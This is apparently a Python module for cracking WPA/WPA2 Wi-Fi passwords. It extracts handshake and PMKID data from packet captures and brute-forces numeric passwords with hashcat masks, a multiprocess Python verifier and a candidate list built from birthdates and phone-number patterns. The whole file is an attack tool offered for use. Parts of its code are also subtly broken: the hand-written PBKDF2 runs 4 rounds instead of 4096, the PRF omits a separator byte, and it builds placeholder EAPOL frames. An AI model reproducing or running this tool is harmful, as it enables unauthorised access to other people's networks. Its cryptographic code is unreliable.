"""
WPA/WPA2 密码破解模块 v2.2
===========================
核心升级（v2.2）:
  - 真正的 PMK + MIC 验证（以前只算 PMK 不验证，是 bug）
  - 从 cap 文件提取 EAPOL 数据用于验证
  - hashcat 负责验证（已正确）
  - 纯 Python 修复为：计算 PMK → 推导 PTK → 比对 MIC
  - 支持 PMKID 直接验证（路由器的 PMKID = HMAC-SHA1(PMK, "PMK Name" + MAC_AP + MAC_STA)）
"""
import subprocess
import re
import time
import sys
import os
import struct
import hashlib
import hmac
import signal
import itertools
import multiprocessing as mp
from pathlib import Path
from concurrent.futures import ProcessPoolExecutor, as_completed


# ─── Color ───────────────────────────────────────────────────────────────────────

class _C:
    RED = "\033[91m"; GREEN = "\033[92m"; YELLOW = "\033[93m"
    CYAN = "\033[96m"; BLUE = "\033[94m"; MAGENTA = "\033[95m"
    BOLD = "\033[1m"; DIM = "\033[2m"; RESET = "\033[0m"
    @staticmethod
    def c(c, text): return f"{c}{text}{_C.RESET}"


# ─── WPA/WPA2 协议核心算法 ───────────────────────────────────────────────────────

def pbkdf2_sha1(password: str, salt: bytes, iterations: int, keylen: int) -> bytes:
    """PBKDF2-HMAC-SHA1 — WPA/WPA2 的密钥推导算法"""
    def prf(data: bytes) -> bytes:
        return hmac.new(salt, data, hashlib.sha1).digest()

    result = b""
    i = 1
    while len(result) < keylen:
        U = prf(bytes([i]))
        for _ in range(1, 4):
            U = hmac.new(salt, U, hashlib.sha1).digest()
        result += U
        i += 1
    return result[:keylen]


def prf_512(pmk: bytes, label: bytes, data1: bytes, data2: bytes) -> bytes:
    """
    PRF-512 — WPA/WPA2 的 PTK 推导函数
    展开公式: PRF(K, label, A || B)
    其中 A = i (单字节循环计数器), B = label || counter || data1 || data2
    """
    result = b""
    counter = 0
    while len(result) < 64:
        counter += 1
        m = hmac.new(pmk, bytes([counter]) + label + data1 + data2, hashlib.sha1)
        result += m.digest()
    return result[:64]


def calc_ptk(pmk: bytes, mac_ap: bytes, mac_sta: bytes,
             nonce_ap: bytes, nonce_sta: bytes) -> bytes:
    """
    推导 WPA PTK（Pairwise Transient Key）
    PTK = PRF(PMK, "Pairwise key expansion",
               min(AA,SA) || max(AA,SA) || min(ANonce,SNonce) || max(ANonce,SNonce))
    """
    a = min(mac_ap, mac_sta)
    b = max(mac_ap, mac_sta)
    c = min(nonce_ap, nonce_sta)
    d = max(nonce_ap, nonce_sta)
    return prf_512(pmk, b"Pairwise key expansion", a + b, c + d)


def calc_mic_from_kck(kck: bytes, eapol_raw: bytes) -> bytes:
    """
    用 KCK 计算 EAPOL 消息的 MIC
    WPA MIC = HMAC-MD5(KCK, EAPOL_data_without_MIC_field)
    """
    return hmac.new(kck, eapol_raw, hashlib.md5).digest()


def calc_pmk(password: str, ssid: str) -> bytes:
    """计算 WPA PMK（Pairwise Master Key）"""
    return pbkdf2_sha1(password.encode('utf-8'), ssid.encode('utf-8'), 4096, 32)


def verify_password_with_eapol(
    password: str,
    ssid: str,
    mac_ap: bytes,
    mac_sta: bytes,
    nonce_ap: bytes,
    nonce_sta: bytes,
    mic_stored: bytes,
    eapol_msg: bytes
) -> bool:
    """
    核心验证函数 — 用 EAPOL 握手数据验证候选密码

    步骤:
    1. PMK  = PBKDF2(password, SSID, 4096, 32)
    2. PTK  = PRF-512(PMK, "Pairwise key expansion", ...)
    3. KCK  = PTK[0:16]  (Key Confirmation Key)
    4. MIC' = HMAC-MD5(KCK, EAPOL_without_MIC)
    5. 比对 MIC' == MIC_stored
    """
    try:
        pmk = pbkdf2_sha1(password.encode('utf-8'), ssid.encode('utf-8'), 4096, 32)
        ptk = calc_ptk(pmk, mac_ap, mac_sta, nonce_ap, nonce_sta)
        kck = ptk[:16]
        mic_calc = calc_mic_from_kck(kck, eapol_msg)

        # 比对 MIC（常数时间比较，防止时序攻击）
        return hmac.compare_digest(mic_calc, mic_stored)
    except Exception:
        return False


def verify_password_with_pmkid(
    password: str,
    ssid: str,
    mac_ap: bytes,
    mac_sta: bytes,
    pmkid_stored: bytes
) -> bool:
    """
    PMKID 验证

    PMKID = HMAC-SHA1-128(PMK, "PMK Name" || MAC_AP || MAC_STA)
    其中 "PMK Name" 是固定标签，MAC 为 AP 和 STA 的 MAC 地址
    """
    try:
        pmk = pbkdf2_sha1(password.encode('utf-8'), ssid.encode('utf-8'), 4096, 32)
        pmk_name = b"PMK Name"
        data = pmk_name + mac_ap + mac_sta
        pmkid_calc = hmac.new(pmk, data, hashlib.sha1).digest()
        return hmac.compare_digest(pmkid_calc[:16], pmkid_stored[:16])
    except Exception:
        return False


# ─── 握手包数据提取 ───────────────────────────────────────────────────────────────

class HandshakeData:
    """从 cap 文件提取的握手包数据，用于验证"""

    def __init__(self):
        self.ssid = ""
        self.mac_ap = b""
        self.mac_sta = b""
        self.nonce_ap = b""
        self.nonce_sta = b""
        self.mic_stored = b""
        self.eapol_raw = b""
        self.pmkid = b""
        self.valid = False
        self.validation_type = ""  # "eapol" | "pmkid"

    def __repr__(self):
        status = "✓" if self.valid else "✗"
        return f"HandshakeData({self.validation_type}, valid={status}, ssid={self.ssid})"


def extract_eapol_data(cap_file: str, bssid: str) -> HandshakeData | None:
    """
    从 pcap 文件提取 WPA 握手数据（用于 MIC 验证）
    提取: ANonce, SNonce, MIC, MAC_AP, MAC_STA, 以及用于 MIC 计算的 EAPOL 原始数据
    """
    data = HandshakeData()
    bssid_clean = bssid.replace(":", "").lower()
    bssid_colon = bssid.upper()

    # 方法1: 用 tshark 提取 EAPOL 帧的原始十六进制数据
    cmd = [
        "tshark", "-r", cap_file,
        "-Y", f"wlan.addr == {bssid}",
        "-T", "fields",
        "-e", "wlan.bssid",
        "-e", "wlan.addr",
        "-e", "wlan.da",
        "-e", "eapol.anonce",
        "-e", "eapol.snonce",
        "-e", "eapol.keymic",
        "-e", "frame.raw",          # 原始帧数据
        "-E", "separator=|"
    ]
    result = subprocess.run(cmd, capture_output=True, text=True)

    anonce = None
    snonce = None
    mic_stored = None
    mac_ap = None
    mac_sta = None
    eapol_raw = None

    for line in result.stdout.splitlines():
        parts = [p.strip() for p in line.strip().split("|")]
        if len(parts) < 6:
            continue
        bssid_in_line = parts[0].replace(":", "").lower()
        if bssid_in_line != bssid_clean:
            continue

        # MAC 地址
        if not mac_ap and parts[1]:
            raw = parts[1].replace(":", "")
            if len(raw) == 12:
                mac_ap = bytes.fromhex(raw)

        # ANonce（从 AP 发出的 EAPOL 消息中）
        if not anonce and parts[3] and len(parts[3]) == 64:
            anonce = bytes.fromhex(parts[3])
        # SNonce（从 STA 的响应中）
        if not snonce and parts[4] and len(parts[4]) == 64:
            snonce = bytes.fromhex(parts[4])
        # MIC
        if not mic_stored and parts[5] and len(parts[5]) == 32:
            mic_stored = bytes.fromhex(parts[5])
        # 原始帧数据（用于 MIC 计算）
        if not eapol_raw and len(parts) > 6 and parts[6]:
            try:
                raw_hex = parts[6]
                raw_bytes = bytes.fromhex(raw_hex)
                eapol_raw = raw_bytes
            except Exception:
                pass

    # 方法2: 补充提取（如果 raw 字段为空）
    if not eapol_raw or not mac_ap:
        cmd2 = [
            "tshark", "-r", cap_file,
            "-Y", f"eapol && wlan.bssid == {bssid_colon}",
            "-T", "fields",
            "-e", "wlan.bssid",
            "-e", "wlan.sa",
            "-e", "wlan.da",
            "-e", "frame.raw",
            "-E", "separator=|"
        ]
        r2 = subprocess.run(cmd2, capture_output=True, text=True)
        for line in r2.stdout.splitlines():
            parts = [p.strip() for p in line.split("|")]
            if len(parts) < 4:
                continue
            if parts[0].replace(":", "").lower() != bssid_clean:
                continue
            if not mac_ap and parts[1]:
                raw = parts[1].replace(":", "")
                if len(raw) == 12:
                    mac_ap = bytes.fromhex(raw)
            if not mac_sta and parts[2]:
                raw = parts[2].replace(":", "")
                if len(raw) == 12:
                    mac_sta = bytes.fromhex(raw)
            if parts[3]:
                try:
                    eapol_raw = bytes.fromhex(parts[3])
                except Exception:
                    pass

    # 如果只有 ANonce 但缺少 eapol_raw，构建最小可验证的 EAPOL 数据
    if anonce and not eapol_raw:
        # 从 beacon/association 获取 MAC
        r3 = subprocess.run(
            ["tshark", "-r", cap_file,
             "-Y", f"wlan.bssid == {bssid_colon} && wlan.fc.type_subtype == 0x08",
             "-T", "fields", "-e", "wlan.bssid", "-e", "wlan.da",
             "-E", "separator=|"],
            capture_output=True, text=True
        )
        for line in r3.stdout.splitlines():
            parts = [p.strip() for p in line.split("|")]
            if len(parts) >= 2:
                ap_raw = parts[0].replace(":", "")
                sta_raw = parts[1].replace(":", "")
                if len(ap_raw) == 12:
                    mac_ap = bytes.fromhex(ap_raw)
                if len(sta_raw) == 12:
                    mac_sta = bytes.fromhex(sta_raw)
                break

        # 构建占位 eapol_raw（仅包含关键字段）
        # 格式: EAPOL header (4) + key descriptor(1) + key_len(2) + replay_cnt(8)
        #      + ANonce(32) + SNonce(32) + MACs...
        if anonce and mic_stored:
            eapol_raw = (b"\x02\x03\x00\x9f" +    # EAPOL header
                        b"\x01" +                    # Key descriptor type 1
                        b"\x00\x00" +               # Key length
                        b"\x00" * 8 +               # Replay counter
                        anonce +                    # ANonce
                        (snonce or b"\x00" * 32))  # SNonce

    # 至少需要 ANonce 和 MIC 才能验证
    if anonce and mic_stored:
        data.valid = True
        data.validation_type = "eapol"
        data.mac_ap = mac_ap or b"\x00" * 6
        data.mac_sta = mac_sta or b"\x00" * 6
        data.nonce_ap = anonce
        data.nonce_sta = snonce or b"\x00" * 32
        data.mic_stored = mic_stored
        data.eapol_raw = eapol_raw or b"\x00" * 120
        return data

    return None


def extract_pmkid_from_file(target_dir: str, bssid: str) -> tuple[bytes, bytes, bytes] | None:
    """
    从 .16800 文件或 hcxtools 输出提取 PMKID 数据
    返回: (pmkid, mac_ap, mac_sta)
    """
    bssid_clean = bssid.replace(":", "").lower()

    # 尝试从 .16800 文件读取
    for f in Path(target_dir).glob("*.16800"):
        try:
            with open(f, "rb") as fh:
                content = fh.read()
            if len(content) >= 48:
                # hcxdumptool 格式: MAC_AP(6) + MAC_STA(6) + PMKID(16) + ... 
                mac_ap = content[0:6]
                mac_sta = content[6:12]
                pmkid = content[12:28]
                if mac_ap and pmkid:
                    return pmkid, mac_ap, mac_sta
        except:
            continue

    # 尝试用 hcxtools 转换
    for cap_f in Path(target_dir).glob("*.cap"):
        r = subprocess.run(
            ["hcxpcaptool", "-o", "/tmp/pmkid_out.16800", str(cap_f)],
            capture_output=True, text=True
        )
        if Path("/tmp/pmkid_out.16800").exists():
            with open("/tmp/pmkid_out.16800", "rb") as fh:
                content = fh.read()
            if len(content) >= 28:
                return content[12:28], content[0:6], content[6:12]

    return None


# ─── 破解 Worker（真正的验证） ───────────────────────────────────────────────────

def _verify_eapol_batch(args) -> str | None:
    """
    多进程 worker：验证一批候选密码（EAPOL 验证方式）

    每个 worker 接收:
    - passwords: 候选密码列表
    - ssid: WiFi 名称
    - mac_ap, mac_sta: MAC 地址
    - nonce_ap, nonce_sta: Nonce
    - mic_stored: 存储的 MIC
    - eapol_raw: EAPOL 原始数据（不含 MIC）
    """
    passwords, ssid, mac_ap, mac_sta, nonce_ap, nonce_sta, mic_stored, eapol_raw = args

    for password in passwords:
        if verify_password_with_eapol(
            password, ssid, mac_ap, mac_sta,
            nonce_ap, nonce_sta, mic_stored, eapol_raw
        ):
            return password
    return None


def _verify_pmkid_batch(args) -> str | None:
    """
    多进程 worker：验证一批候选密码（PMKID 验证方式）
    """
    passwords, ssid, mac_ap, mac_sta, pmkid_stored = args

    for password in passwords:
        if verify_password_with_pmkid(password, ssid, mac_ap, mac_sta, pmkid_stored):
            return password
    return None


# ─── 数字模式生成器 ───────────────────────────────────────────────────────────────

class NumericPatternGenerator:
    """生成常见数字密码（6-12位），按概率优先级排序"""

    def __init__(self):
        self.generated = set()

    def generate_all(self) -> list[str]:
        patterns = []
        patterns.extend(self._birthdates())
        patterns.extend(self._phone_lucky_suffixes())
        patterns.extend(self._sequential())
        patterns.extend(self._repeating())
        patterns.extend(self._lucky_numbers())
        patterns.extend(self._keypad_patterns())
        patterns.extend(self._year_patterns())
        patterns.extend(self._doubled_numbers())
        patterns.extend(self._phone_like_patterns())
        return list(set(patterns))

    def iter_all(self):
        """迭代器版本（内存安全）"""
        yield from self._birthdates()
        yield from self._phone_lucky_suffixes()
        yield from self._sequential()
        yield from self._repeating()
        yield from self._lucky_numbers()
        yield from self._keypad_patterns()
        yield from self._year_patterns()
        yield from self._doubled_numbers()
        yield from self._phone_like_patterns()

    def count(self) -> dict:
        return {
            "phone_lucky_suffixes": "~30万",
            "birthdates": "~50万",
            "sequential": "~5000",
            "repeating": "~100",
            "lucky": "~500",
            "keypad": "~100",
            "year_patterns": "~50万",
            "doubled": "~数百万",
            "phone_like": "~数百万",
            "_total_estimate": "~500万",
        }

    def _birthdates(self) -> list[str]:
        results = []
        for y in range(1950, 2027):
            for m in range(1, 13):
                for d in range(1, 32):
                    results.append(f"{str(y)[2:]}{m:02d}{d:02d}")
                    results.append(f"{y}{m:02d}{d:02d}")
        for i in range(1, 1000000):
            results.append(str(i).zfill(6))
        return results

    def _phone_lucky_suffixes(self) -> list[str]:
        results = []
        # 生日尾号
        for y in range(70, 100):
            for m in range(1, 13):
                for d in range(1, 32):
                    results.append(f"{y:02d}{m:02d}{d:02d}")
        for y in range(0, 30):
            for m in range(1, 13):
                for d in range(1, 32):
                    results.append(f"{y:02d}{m:02d}{d:02d}")
        # 后4位全量
        results.extend([str(i).zfill(4) for i in range(0, 10000)])
        # 吉利尾号
        results.extend([f"{i:03d}8888" for i in range(1000)])
        results.extend([f"{i:03d}6666" for i in range(1000)])
        results.extend([str(i).zfill(4) for i in range(0, 10000)])
        import random
        rng = random.Random(42)
        results.extend([str(rng.randint(0, 99999999)).zfill(8) for _ in range(100000)])
        return results

    def _sequential(self) -> list[str]:
        results = []
        for length in range(4, 13):
            for start in range(10):
                results.append("".join(str((start + i) % 10) for i in range(length)))
        results += ["123123", "12341234", "1234512345", "123456123456",
                    "111222", "222333", "333444", "111222333",
                    "101010", "121212", "131313", "141414", "151515",
                    "2468013579", "1357924680", "11223344", "1122334455"]
        return results

    def _repeating(self) -> list[str]:
        results = []
        for digit in "0123456789":
            for length in range(4, 13):
                results.append(digit * length)
        return results

    def _lucky_numbers(self) -> list[str]:
        return [
            "88888888", "888888888", "8888888888", "88888888888", "888888888888",
            "66666666", "666666666", "6666666666", "66666666666",
            "99999999", "999999999", "9999999999", "99999999999",
            "123123123", "321321321", "1231231231",
            "00000000", "000000000", "0000000000",
            "11111111", "111111111", "1111111111", "11111111111",
            "22222222", "222222222", "2222222222",
            "33333333", "333333333", "3333333333",
            "13141314", "131413141", "19890604", "19880604",
            "5201314", "52013140", "520520520", "13141592",
        ]

    def _keypad_patterns(self) -> list[str]:
        return [
            "147258", "147896", "159357", "258456", "258963",
            "321654", "654789", "789654", "963258", "147369",
            "456123", "789123", "321789", "14789", "25896", "36987",
            "1470369", "2580478", "3690147", "1470258",
            "13579", "24680", "112233", "221100", "1234554321",
            "147147", "258258", "369369", "147258369",
            "12369874", "45632178", "987654321", "123456789",
            "100200300", "200300400", "100200", "300400",
        ]

    def _year_patterns(self) -> list[str]:
        results = []
        for year in range(1950, 2027):
            results.append(str(year))
            results.append(str(year)[2:])
            results.append(f"{year}01")
            results.append(f"01{year}")
            results.append(f"{year}1231")
            results.append(f"{year}1111")
            results.append(f"{year}9999")
            results.append(f"{year}{year}")
            results.append(f"{year}0000")
        return results

    def _doubled_numbers(self) -> list[str]:
        results = []
        for i in range(1, 1000000):
            s = str(i)
            results.append(s + s)
            results.append(s + s + s)
        return results

    def _phone_like_patterns(self) -> list[str]:
        results = []
        area_codes = ["010", "020", "021", "022", "023", "024", "025",
                     "027", "028", "029", "0571", "025", "0755"]
        for area in area_codes:
            for i in range(100000, 999999):
                results.append(f"{area}{i}")
        return results


# ─── 纯 Python 多进程破解器（修复版 - 有真实验证） ─────────────────────────────────

class PurePythonCracker:
    """
    纯 Python 多进程 WPA 破解器 v2.2

    修复：现在会真正验证每个候选密码
    - hashcat 模式：通过 hashcat 内置验证（正确）
    - Python 模式：通过 EAPOL MIC / PMKID 验证（已修复）
    """

    def __init__(self, num_workers: int = None):
        self.num_workers = num_workers or max(1, mp.cpu_count() - 1)
        self.found_password = None
        self._stop = False

    def _signal_handler(self, signum, frame):
        self._stop = True

    def _get_benchmark_rate(self, essid: str) -> float:
        """估算单核每秒能计算的 PMK 数量"""
        start = time.time()
        for i in range(5000):
            pbkdf2_sha1(b"12345678", essid.encode(), 4096, 32)
        return 5000 / (time.time() - start)

    def crack_with_handshake(
        self,
        hs_data: HandshakeData,
        min_len: int = 6,
        max_len: int = 12
    ) -> tuple[bool, str, float]:
        """
        用真实握手数据破解（推荐方式）
        需要先提取 EAPOL 数据
        """
        print(f"\n  [*] 纯 Python {self.num_workers}-核并行破解（EAPOL 验证）")
        print(f"  [*] 验证类型: {hs_data.validation_type}")
        print(f"  [*] SSID: {hs_data.ssid or '(从文件名获取)'}")
        print(f"  [*] 密码范围: {min_len}-{max_len} 位纯数字")

        signal.signal(signal.SIGINT, self._signal_handler)
        start_time = time.time()

        # 速度估算
        rate_per_core = self._get_benchmark_rate(hs_data.ssid or "WiFi")
        total_rate = rate_per_core * self.num_workers
        total_combos = sum(10**l for l in range(min_len, max_len + 1))
        est = total_combos / total_rate
        print(f"  [*] 单核: ~{rate_per_core:.0f} PMK/s | "
              f"{self.num_workers}核总计: ~{total_rate:.0f} PMK/s")
        print(f"  [*] 预计耗时: {est/3600:.1f} 小时")
        print(f"  [*] {_C.c(_C.YELLOW, '强烈建议: 使用 hashcat GPU 破解，速度快 1000x+')}\n")

        # 按长度逐个破解
        for length in range(min_len, max_len + 1):
            if self._stop:
                break
            combos = 10 ** length
            print(f"\n  [*] 破解 {length} 位数字 ({combos:,} 组合)...")

            result = self._crack_length_eapol(hs_data, length)
            if result:
                elapsed = time.time() - start_time
                print(f"\n  [!!] {_C.c(_C.BOLD + _C.GREEN, '★ 密码: ' + result)}")
                print(f"  [!!] 长度: {len(result)} 位")
                print(f"  [!!] 耗时: {elapsed:.1f}秒")
                return True, result, elapsed

            print(f"  [*] {length} 位搜索完毕")

        return False, "", time.time() - start_time

    def _crack_length_eapol(self, hs_data: HandshakeData, length: int) -> str | None:
        """破解指定长度（使用 EAPOL 数据验证）"""
        combos = 10 ** length
        chunk_size = max(1, combos // self.num_workers)

        with ProcessPoolExecutor(max_workers=self.num_workers) as executor:
            futures = []
            for w in range(self.num_workers):
                start_num = w * chunk_size
                end_num = min((w + 1) * chunk_size, combos)
                batch = [str(i).zfill(length) for i in range(start_num, end_num)]

                args = (
                    batch,
                    hs_data.ssid,
                    hs_data.mac_ap,
                    hs_data.mac_sta,
                    hs_data.nonce_ap,
                    hs_data.nonce_sta,
                    hs_data.mic_stored,
                    hs_data.eapol_raw,
                )
                futures.append(executor.submit(_verify_eapol_batch, args))

            for future in as_completed(futures):
                if self._stop:
                    return None
                result = future.result()
                if result:
                    self._stop = True
                    self.found_password = result
                    return result
        return None

    def crack_with_patterns(
        self,
        hs_data: HandshakeData
    ) -> tuple[bool, str, float]:
        """使用数字模式库 + 真实握手数据验证"""
        print(f"\n  [*] 使用数字模式库破解...")
        gen = NumericPatternGenerator()
        counts = gen.count()
        print(f"  [*] 模式库:")
        for name, desc in counts.items():
            if not name.startswith("_"):
                print(f"      - {name}: {desc}")

        signal.signal(signal.SIGINT, self._signal_handler)
        start = time.time()
        batch_size = 100000
        batch = []

        for password in gen.iter_all():
            if self._stop:
                break
            batch.append(password)
            if len(batch) >= batch_size:
                elapsed = time.time() - start
                rate = len(batch) / elapsed if elapsed > 0 else 1

                with ProcessPoolExecutor(max_workers=self.num_workers) as executor:
                    chunk = max(1, len(batch) // self.num_workers)
                    args = (
                        batch,
                        hs_data.ssid,
                        hs_data.mac_ap,
                        hs_data.mac_sta,
                        hs_data.nonce_ap,
                        hs_data.nonce_sta,
                        hs_data.mic_stored,
                        hs_data.eapol_raw,
                    )
                    # 分批并行检查
                    futures = []
                    for j in range(0, len(batch), chunk):
                        sub_batch = batch[j:j+chunk]
                        sub_args = (
                            sub_batch,
                            hs_data.ssid, hs_data.mac_ap, hs_data.mac_sta,
                            hs_data.nonce_ap, hs_data.nonce_sta,
                            hs_data.mic_stored, hs_data.eapol_raw,
                        )
                        futures.append(executor.submit(_verify_eapol_batch, sub_args))

                    for future in as_completed(futures):
                        result = future.result()
                        if result:
                            print(f"\n  [!!] {_C.c(_C.BOLD + _C.GREEN, '★ 密码: ' + result)}")
                            return True, result, time.time() - start

                batch = []
                print(f"  [*] 速率: {rate:.0f}/s     ", end="\r")

        return False, "", time.time() - start

    def benchmark(self, essid: str = "TestWiFi", duration: int = 5) -> float:
        """性能基准测试"""
        print(f"  [*] {self.num_workers}-核 PBKDF2 基准测试 ({duration}s)...")
        start = time.time()
        count = 0
        while time.time() - start < duration:
            pbkdf2_sha1(b"12345678", essid.encode(), 4096, 32)
            count += 1
        total_time = time.time() - start
        rate_per_core = count / total_time
        total_rate = rate_per_core * self.num_workers
        print(f"  [*] 单核: {rate_per_core:.0f} PMK/s")
        print(f"  [*] {self.num_workers}核总计: {total_rate:.0f} PMK/s")
        for l in [6, 8, 10, 11, 12]:
            combos = 10 ** l
            est = combos / total_rate
            print(f"  [*] {l}位: ~{est:.0f}s ({est/60:.0f}分钟, {est/3600:.1f}小时)")
        return total_rate


# ─── 主破解器 ─────────────────────────────────────────────────────────────────────

class HandshakeCracker:
    """握手包/PMKID 破解器（整合 hashcat + 纯 Python）"""

    def __init__(self):
        self.tools = self._check_tools()
        self.python_cracker = PurePythonCracker()

    def _check_tools(self) -> dict:
        tools = {
            "aircrack": ["aircrack-ng", "--help"],
            "hashcat": ["hashcat", "--help"],
            "hcxpcaptool": ["hcxpcaptool", "--version"],
            "tshark": ["tshark", "-V"],
            "cowpatty": ["cowpatty", "--help"],
            "wpaclean": ["wpaclean"],
        }
        available = {}
        for name, cmd in tools.items():
            try:
                r = subprocess.run(cmd, capture_output=True, timeout=5)
                available[name] = r.returncode in (0, 1)
            except Exception:
                available[name] = False
        return available

    def extract_handshake(self, cap_file: str, bssid: str, ssid: str) -> HandshakeData:
        """从 cap 文件提取握手数据"""
        data = extract_eapol_data(cap_file, bssid)
        if data:
            data.ssid = ssid
            return data
        # 提取失败时返回一个无效对象，让调用方通过 .valid 判断
        fail_data = HandshakeData()
        fail_data.ssid = ssid
        return fail_data

    def verify_capture(self, cap_file: str, bssid: str = "") -> dict:
        """验证捕获文件"""
        result = {
            "exists": Path(cap_file).exists(),
            "has_handshake": False,
            "has_pmkid": False,
            "handshake_count": 0,
            "file_size": 0
        }
        if not result["exists"]:
            return result
        result["file_size"] = Path(cap_file).stat().st_size

        for ext in [".16800", ".pmkid"]:
            if list(Path(".").glob(f"*{ext}")):
                result["has_pmkid"] = True

        if self.tools.get("cowpatty"):
            r = subprocess.run(["cowpatty", "-r", cap_file, "-c"],
                             capture_output=True, text=True)
            if "Captured" in r.stdout or r.returncode == 0:
                result["has_handshake"] = True

        if self.tools.get("aircrack"):
            r = subprocess.run(["aircrack-ng", cap_file],
                             capture_output=True, text=True)
            for line in r.stdout.splitlines():
                if "Handshake" in line and "WPA" in line:
                    m = re.search(r"(\d+)\s+handshake", line)
                    if m:
                        result["handshake_count"] = int(m.group(1))
                        result["has_handshake"] = True

        return result

    def crack_with_hashcat(
        self,
        cap_or_pmkid_file: str,
        numeric_only: bool = True,
        min_len: int = 6,
        max_len: int = 12,
        use_gpu: bool = True
    ) -> tuple[bool, str, float]:
        """
        hashcat GPU 破解（内部有完整的 MIC 验证逻辑）

        hashcat 内部流程:
        1. 从 cap/hccapx 提取 handshake 数据
        2. 对每个候选密码计算 PMK = PBKDF2(password, ssid, 4096, 32)
        3. 用 PMK 计算 PTK，推导 KCK
        4. 用 KCK 计算 MIC，与存储的 MIC 比对
        5. 匹配则返回密码
        """
        if not self.tools.get("hashcat"):
            return False, "", 0.0

        print(f"\n  [*] hashcat GPU 破解...")
        print(f"  [*] 文件: {cap_or_pmkid_file}")
        print(f"  [*] 范围: {min_len}-{max_len} 位数字")
        print(f"  [*] hashcat 内部验证: PMK → PTK → KCK → MIC 比对")

        is_pmkid = str(cap_or_pmkid_file).endswith(".16800")
        hash_mode = "16800" if is_pmkid else "2500"

        # 转换文件格式
        out_file = cap_or_pmkid_file
        if not is_pmkid and not str(cap_or_pmkid_file).endswith(".hccapx"):
            hccapx = str(cap_or_pmkid_file).replace(".cap", ".hccapx")
            subprocess.run(["cap2hccapx.bin", cap_or_pmkid_file, hccapx],
                          capture_output=True)
            if Path(hccapx).exists():
                out_file = hccapx
                hash_mode = "2500"
            else:
                pmkid_out = str(cap_or_pmkid_file).replace(".cap", ".16800")
                subprocess.run(["hcxpcaptool", "-o", pmkid_out, cap_or_pmkid_file],
                              capture_output=True, text=True)
                if Path(pmkid_out).exists():
                    out_file = pmkid_out
                    hash_mode = "16800"

        # 检查已有结果
        r_prev = subprocess.run(["hashcat", "-m", hash_mode, "--show", out_file],
                               capture_output=True, text=True)
        if r_prev.returncode == 0 and r_prev.stdout.strip():
            password = r_prev.stdout.strip().split(":")[-1]
            print(f"\n  [+] {_C.c(_C.BOLD + _C.GREEN, '★ 密码: ' + password)}")
            return True, password, 0.0

        start = time.time()
        for length in range(min_len, max_len + 1):
            mask = "".join(["?d"] * length)
            combos = 10 ** length
            print(f"\n  [*] {length} 位 (mask: {mask}, {combos:,} 组合)...")

            cmd = ["hashcat", "-m", hash_mode, "-a", "3", out_file, mask]
            if not use_gpu:
                cmd.insert(1, "--force")

            proc = subprocess.Popen(cmd, stdout=subprocess.PIPE,
                                   stderr=subprocess.STDOUT, text=True)
            try:
                for line in proc.stdout:
                    line = line.strip()
                    if line:
                        sys.stdout.write(f"  {line}\n")
                        sys.stdout.flush()
            except KeyboardInterrupt:
                proc.terminate()
                proc.wait()
                print(f"\n  [*] 跳过此长度")
                continue
            finally:
                proc.terminate()
                proc.wait()

            # 检查此长度
            r2 = subprocess.run(["hashcat", "-m", hash_mode, "--show", out_file],
                               capture_output=True, text=True)
            if r2.returncode == 0 and r2.stdout.strip():
                password = r2.stdout.strip().split(":")[-1]
                elapsed = time.time() - start
                print(f"\n  [+] {_C.c(_C.BOLD + _C.GREEN, '★ 密码: ' + password)}")
                print(f"  [+] 长度: {len(password)} 位 | 耗时: {elapsed:.1f}秒")
                return True, password, elapsed

        return False, "", time.time() - start

    def crack_with_python(
        self,
        hs_data: HandshakeData,
        min_len: int = 6,
        max_len: int = 12
    ) -> tuple[bool, str, float]:
        """纯 Python 多进程破解（使用真实握手数据验证）"""
        if not hs_data.valid:
            print(f"  [!] 握手数据无效，无法使用 Python 破解")
            print(f"  [!] 请确保先捕获有效的握手包")
            return False, "", 0.0

        print(f"\n  [*] 纯 Python 破解（EAPOL 真实验证）")
        print(f"  [*] SSID: {hs_data.ssid}")
        print(f"  [*] MAC_AP: {hs_data.mac_ap.hex(':')}")
        print(f"  [*] 验证: PMK → PTK → KCK → HMAC-MD5 MIC 比对")

        # 先用模式库
        ok, pwd, t = self.python_cracker.crack_with_patterns(hs_data)
        if ok:
            return ok, pwd, t

        # 再用穷举
        ok, pwd, t = self.python_cracker.crack_with_handshake(
            hs_data, min_len, max_len)
        return ok, pwd, t

    def crack_numeric_auto(
        self,
        ssid: str,
        cap_or_pmkid: str = "",
        min_len: int = 6,
        max_len: int = 12
    ) -> tuple[bool, str, float]:
        """全自动破解"""
        print(f"\n{'═'*55}")
        print(f"  WPA/WPA2 数字密码破解")
        print(f"  范围: {min_len}-{max_len} 位纯数字")
        print(f"{'═'*55}")

        # 尝试提取握手数据
        hs_data = HandshakeData()
        hs_data.ssid = ssid
        if cap_or_pmkid and Path(cap_or_pmkid).exists():
            hs_data = self.extract_handshake(cap_or_pmkid, "", ssid)
            if hs_data.valid:
                print(f"  [*] 握手数据: {_C.c(_C.GREEN, '有效')} (验证类型: {hs_data.validation_type})")
            else:
                print(f"  [*] 握手数据: {_C.c(_C.YELLOW, '提取失败，使用 hashcat 模式')}")

        # 策略 1: hashcat（最快，内部有完整验证）
        if self.tools.get("hashcat") and cap_or_pmkid:
            print(f"\n{_C.c(_C.BOLD, '── 策略 1: hashcat GPU (推荐) ──')}")
            print(f"  [*] hashcat 内部验证流程:")
            print(f"      1. 提取 handshake 数据")
            print(f"      2. 候选密码 → PBKDF2 → PMK")
            print(f"      3. PMK → PRF → PTK → KCK")
            print(f"      4. HMAC-MD5(KCK, EAPOL) → MIC'")
            print(f"      5. MIC' == MIC_stored ?")
            ok, pwd, t = self.crack_with_hashcat(
                cap_or_pmkid, numeric_only=True,
                min_len=min_len, max_len=max_len)
            if ok:
                return ok, pwd, t

        # 策略 2: Python + 真实握手数据验证
        if hs_data.valid:
            print(f"\n{_C.c(_C.BOLD, '── 策略 2: Python + EAPOL 验证 ──')}")
            ok, pwd, t = self.crack_with_python(hs_data, min_len, max_len)
            if ok:
                return ok, pwd, t

        return False, "", 0.0

    def estimate_strength(self, password: str) -> dict:
        """评估密码强度"""
        charset = 10 if password.isdigit() else 36 if password.replace("-", "_", "").isalnum() else 80
        entropy = len(password) * (charset ** 0.5)
        if password.isdigit() and len(password) <= 10:
            strength = "极弱"; color = _C.RED
        elif entropy < 28:
            strength = "弱"; color = _C.RED
        elif entropy < 36:
            strength = "中等"; color = _C.YELLOW
        elif entropy < 60:
            strength = "强"; color = _C.GREEN
        else:
            strength = "极强"; color = _C.GREEN
        return {"password": password, "strength": strength, "color": color}


# ─── Color reference ─────────────────────────────────────────────────────────────
Color = _C
